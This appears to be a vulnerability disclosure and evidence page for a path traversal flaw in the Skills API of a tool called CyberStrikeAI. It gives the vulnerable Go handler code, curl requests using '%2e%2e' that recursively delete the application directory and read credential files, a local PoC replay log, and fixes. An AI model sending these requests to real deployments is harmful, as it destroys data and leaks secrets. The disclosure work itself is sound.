# CyberStrikeAI 1.7.20 — Skills path traversal, arbitrary file read (CAN-2026-2045070)

**MITRE CAN:** CAN-2026-2045070
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Submission writeup

```
# 01 - CyberStrikeAI 提交材料（直接复制粘贴）

## 【Title】
Path traversal in Skills API allows arbitrary directory deletion and arbitrary file read (unvalidated `:name` in multiple handlers)

## 【Affected product】
CyberStrikeAI — all versions to date (verified against master commit 470eb5e; version in config.example.yaml: v1.7.20)

## 【CWE / CVSS】
- CWE-22 (Path Traversal), CWE-73 (External Control of File Name or Path)
- CVSS 3.1: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (= 8.8, High)
  - read variant alone: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` (~6.5, Medium-High)

## 【Body — 从这里整段复制】

Multiple HTTP handlers in the Skills API use the user-controlled route parameter `:name` as a filesystem path component without validation. The whitelist validator `isValidSkillName()` exists in the same file and is applied in `CreateSkill`, but it is missing in `DeleteSkill`, `UpdateSkill`, `GetSkill` and `GetSkillPackageFile`, so the invariant is only enforced on one of five paths.

Root cause (`internal/handler/skills.go`):

```go
func (h *SkillsHandler) DeleteSkill(c *gin.Context) {
    skillName := c.Param("name")                              // unvalidated
    skillDir := filepath.Join(h.skillsRootAbs(), skillName)   // line 462
    if err := os.RemoveAll(skillDir); err != nil { ... }      // line 463 — recursive delete
}
```

`skillpackage.SkillDir()` performs a plain `filepath.Join(skillsRoot, skillID)` with no containment check, so `skillID = ".."` lifts the root to the parent of the skills directory. In a default deployment `skills_dir` is `./skills` next to the config file, so the parent is the application root (config.yaml, SQLite databases, logs).

### Impact

1. `DELETE /api/skills/%2e%2e` → `os.RemoveAll(<app-root>)` — a single request recursively destroys the application data directory (availability/integrity).
2. `GET /api/skills/%2e%2e/file?path=<file>` → reads files outside the skills root (confidentiality), e.g. config.yaml with secrets, SQLite database files. Requires only `skills:read`, which every built-in read-only/operator/auditor role receives via the `*:read` suffix rule.
3. `PUT /api/skills/%2e%2e` (UpdateSkill) reaches the same unvalidated join with a write.

### Steps to reproduce (reproduced on a local instance, no production systems touched)

Environment: source build `go build -o cyberstrike-ai cmd/server/main.go` (Go 1.26.4), started with `./cyberstrike-ai --http -config config.yaml` on 127.0.0.1:8090, `skills_dir` pointed at a sandbox directory; admin bootstrap password printed once on first start.

1. Pre-attack canary state:
```
$ find sandbox -type f
sandbox/CANARY_DO_NOT_DELETE.txt
sandbox/skills/demo-skill/SKILL.md
```
2. Login and issue the delete:
```
$ curl -X DELETE "http://127.0.0.1:8090/api/skills/%2e%2e" -H "Authorization: Bearer <admin session token>"
HTTP 200  {"affected_roles":null,"message":"skill已删除"}
```
3. Post-attack state — the parent directory of the skills root (containing the canary) is gone:
```
$ ls -la sandbox/
ls: sandbox/: No such file or directory
```
4. Arbitrary file read (file outside the skills root; `credentials.env` was placed in the parent dir):
```
$ curl -G "http://127.0.0.1:8090/api/skills/%2e%2e/file" --data-urlencode "path=credentials.env" -H "Authorization: Bearer <token>"
HTTP 200  {"content":"DB_PASSWORD=...\nAPI_KEY=...","path":"credentials.env"}
```
5. Server logs corroborate the actor-supplied traversal value:
```
{"msg":"删除skill成功","skill":".."}     [GIN] 200 | DELETE "/api/skills/.."
[GIN] 200 | GET "/api/skills/../file?path=credentials.env"
```
Note: traversal depth via the URL is limited to one level (`..%2f..` returns 404 because it leaves the routed path). The read variant can additionally target any file under the parent directory.

### Suggested fix

1. Apply `isValidSkillName()` to every `:name` handler (Delete/Update/Get/GetSkillPackageFile), not only CreateSkill;
2. Enforce containment inside `skillpackage.SkillDir()` / `ReadPackageFile()` (`filepath.Rel` prefix check after `Join+Clean`), so the invariant does not depend on each handler remembering to validate;
3. In `DeleteSkill`, assert the target is an existing skill directory under the skills root before `RemoveAll`.

### Credits
Reported by @waterhunter2000-svg (with local-instance PoC evidence available on request).

## 【复制结束】

> 提交时：勾选 Request CVE ID；CVSS 填 `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`。
```

## PoC replay transcript

```
══════════ 步骤0: 环境检查 ══════════
binary : /Users/nicolas/AI/ai_security/AutoCVE/projects/cyberstrikeai-verify/source/cyberstrike-ai (self-built @470eb5e)
work   : /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091

══════════ 步骤1: 搭建隔离复测环境 ══════════
17:  port: 8091
389:  path: /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091/data/conversations.db
413:  tools_dir: /Users/nicolas/AI/ai_security/AutoCVE/projects/cyberstrikeai-verify/source/tools
427:  port: 8081 # MCP 服务器端口
566:skills_dir: /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091/sandbox/skills

══════════ 步骤2: 启动实例 :8091 ══════════
一次性 admin 密码已从启动日志提取（u7Nb***，仅本次运行有效）

══════════ 步骤3: 登录 ══════════
token: 5f77ff7d***

══════════ 步骤4: 对照——正常读取（应成功）══════════
{"content":"# demo skill\n","path":"SKILL.md"}
[PASS] 正常文件读取可用

══════════ 步骤5: 漏洞1——路径穿越任意文件读取 ══════════
{"content":"TOP_SECRET_CANARY_1791081989\n","path":"secret_poc.txt"}
[PASS] 读到 skills 根之外的小金丝雀: TOP_SECRET_CANARY_1791081989

══════════ 步骤6: 漏洞2——路径穿越递归删除 ══════════
攻击前 sandbox/: CANARY_DO_NOT_DELETE.txt secret_poc.txt skills 
DELETE /api/skills/%2e%2e -> {"affected_roles":null,"message":"skill已删除"}
[PASS] 删除接口返回成功
[PASS] sandbox/ 整目录（含金丝雀）已被递归删除

══════════ 步骤7: 服务端日志留档 ══════════
[GIN] 2026/10/04 - 10:46:30 | 200 |     207.833µs |       127.0.0.1 | GET      "/api/skills/demo-skill/file?path=SKILL.md"
[GIN] 2026/10/04 - 10:46:30 | 200 |     121.291µs |       127.0.0.1 | GET      "/api/skills/../file?path=secret_poc.txt"
{"level":"info","timestamp":"2026-10-04T10:46:30.578+0800","caller":"handler/skills.go:474","msg":"删除skill成功","skill":".."}
[GIN] 2026/10/04 - 10:46:30 | 200 |    1.044334ms |       127.0.0.1 | DELETE   "/api/skills/.."

══════════ 复测完成（4/4 门禁通过）══════════
工作目录: /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091 (server.log / config.yaml)
```

## Binary sha256

```
d9b919e04ce7fd962170de767532bd66600a1db61118e659c94b942e9646cef6
```
